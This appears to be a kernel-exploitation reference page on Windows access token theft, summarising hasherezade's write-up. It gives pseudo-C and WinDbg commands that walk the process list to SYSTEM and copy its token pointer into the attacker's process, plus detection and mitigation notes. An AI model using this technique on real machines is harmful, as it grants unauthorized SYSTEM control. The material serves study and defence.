# Access token theft via arbitrary kernel R/W (hasherezade)

> Walk the `_EPROCESS` list to the SYSTEM process (PID 4), read its `Token`, and overwrite your own process's `Token` pointer with it — a data-only swap that hands an unprivileged process a SYSTEM security context.

## Mechanism

!!! note "Why copying one pointer escalates the whole process"
    On Windows every process is described by an `nt!_EPROCESS` structure,
    and its security context is reached through a single field — `Token`
    — which is an `_EX_FAST_REF` pointing at an `nt!_TOKEN`. All access
    checks (file, object, privilege, impersonation) consult that token.

    The invariant being abused is that the kernel trusts whatever `Token`
    pointer it finds in `_EPROCESS` — there is no per-process
    cryptographic binding between an `_EPROCESS` and "its" token. So if
    you make your `_EPROCESS.Token` point at the SYSTEM process's token
    object, every subsequent access check evaluates your process against
    SYSTEM's context. You did not create privileges; you borrowed an
    existing, fully-privileged token object.

    The SYSTEM process (`PID 4`) is a stable, reliable source: it always
    exists and always holds the all-powerful SYSTEM token. To find it you
    use the fact that `_EPROCESS` structures are threaded together by the
    `ActiveProcessLinks` `LIST_ENTRY`, a circular doubly-linked list. By
    following `Flink` and comparing `UniqueProcessId` to 4 you reach the
    SYSTEM `_EPROCESS`.

    One subtlety: `Token` is an `_EX_FAST_REF`, so the low bits encode a
    reference count, not address bits. You must mask them off when
    reading the pointer value, and when writing you write the masked
    SYSTEM token value into your own `Token` field (optionally OR-ing your
    original refcount bits back in for stability). This is a pure
    data-only technique: no code execution in the kernel is required, only
    a read primitive (to walk the list and fetch the token) and a write
    primitive (to overwrite your `Token`).

## Walkthrough

You arrive here with an arbitrary kernel read/write primitive obtained
from some bug. Offsets below are build-specific — confirm them in a
debugger (`dt nt!_EPROCESS`) for the target kernel. hasherezade's
original write-up demonstrates the 32-bit case (Token at `+0xF8`,
masking the low 3 bits of the `_EX_FAST_REF`).

### 1. Anchor on an _EPROCESS

Resolve the current `_EPROCESS` base. From a thread context the classic
chain is the processor block down to the current process:

```
KPCR -> KPRCB -> CurrentThread (_KTHREAD) -> ApcState.Process (_KPROCESS)
```

`_KPROCESS` is the first member of `_EPROCESS`, so its base address is
the `_EPROCESS` base.

### 2. Walk ActiveProcessLinks to PID 4

```c
// pseudo-C over a KernelRead(addr) primitive; offsets are build-specific
// (example offsets shown for one x64 build)
#define OFF_UNIQUE_PID   0x2e0   // _EPROCESS.UniqueProcessId
#define OFF_APLINKS      0x2e8   // _EPROCESS.ActiveProcessLinks (Flink)
#define OFF_TOKEN        0x4b8   // _EPROCESS.Token (_EX_FAST_REF)

ULONG64 eproc = current_eprocess;     // from step 1
ULONG64 sys   = 0;

ULONG64 start = eproc;
do {
    ULONG64 pid = KernelRead(eproc + OFF_UNIQUE_PID);
    if (pid == 4) { sys = eproc; break; }   // SYSTEM
    // Flink points at the NEXT entry's ActiveProcessLinks; back up to its base
    ULONG64 flink = KernelRead(eproc + OFF_APLINKS);
    eproc = flink - OFF_APLINKS;
} while (eproc != start);
```

### 3. Read SYSTEM's token (mask the _EX_FAST_REF)

```c
ULONG64 sys_token = KernelRead(sys + OFF_TOKEN) & ~0xFULL;   // clear refcount bits
```

(In the 32-bit original the mask is `& 0xFFFFFFF8`, clearing 3 low
bits.)

### 4. Overwrite our own token

```c
ULONG64 my_token_field = KernelRead(current_eprocess + OFF_TOKEN);
ULONG64 refcnt         = my_token_field & 0xF;          // keep our refcount
KernelWrite(current_eprocess + OFF_TOKEN, sys_token | refcnt);
```

### 5. Confirm SYSTEM

No new process is needed — the *current* process now evaluates as
SYSTEM. Spawning a shell from it yields a SYSTEM shell:

```
C:\> whoami
nt authority\system
```

### WinDbg dry-run of the same idea

You can rehearse the read/write by hand before scripting it:

```
kd> !process 0 0 System
    PROCESS ffff... SessionId: none  Cid: 0004 ...
kd> ? poi(ffff<SYSTEM_EPROCESS>+0x4b8) & 0xFFFFFFFFFFFFFFF0   ; SYSTEM token
kd> eq <CUR_EPROCESS>+0x4b8 <that value>                      ; steal it
```

This is the pointer-swap sibling of the data-only privilege bitmap edit
(see _TOKEN privilege bitmap overwrite): there you enable already-present
privileges in your own token; here you replace the token wholesale with
SYSTEM's. The Linux analogue is overwriting the `cred` struct — see
[commit_creds](commit-creds.md) and
[cred struct overwrite](cred-struct-overwrite.md).

## Detection

- A process whose `_EPROCESS.Token` points at the same object as the
  SYSTEM process, despite a non-SYSTEM origin, is a clear tampering
  signal; EDR/hypervisor can reconcile token ownership.
- Sudden SYSTEM-level actions from a process that started unprivileged,
  with no legitimate impersonation/logon, indicates a token swap.

## Mitigation

- Remove the underlying arbitrary kernel R/W bug; VBS/HVCI and kernel
  CFG raise the cost of obtaining one.
- Hypervisor-enforced token protection (e.g. monitoring writes to
  `_EPROCESS.Token`) can catch the swap out of band.

## References

- [hasherezade — Starting with Windows Kernel Exploitation part 3: stealing the Access Token](https://hshrzd.wordpress.com/2017/06/22/starting-with-windows-kernel-exploitation-part-3-stealing-the-access-token/)
- [ired.team — How kernel exploits abuse tokens for privilege escalation](https://www.ired.team/miscellaneous-reversing-forensics/windows-kernel-internals/how-kernel-exploits-abuse-tokens-for-privilege-escalation)
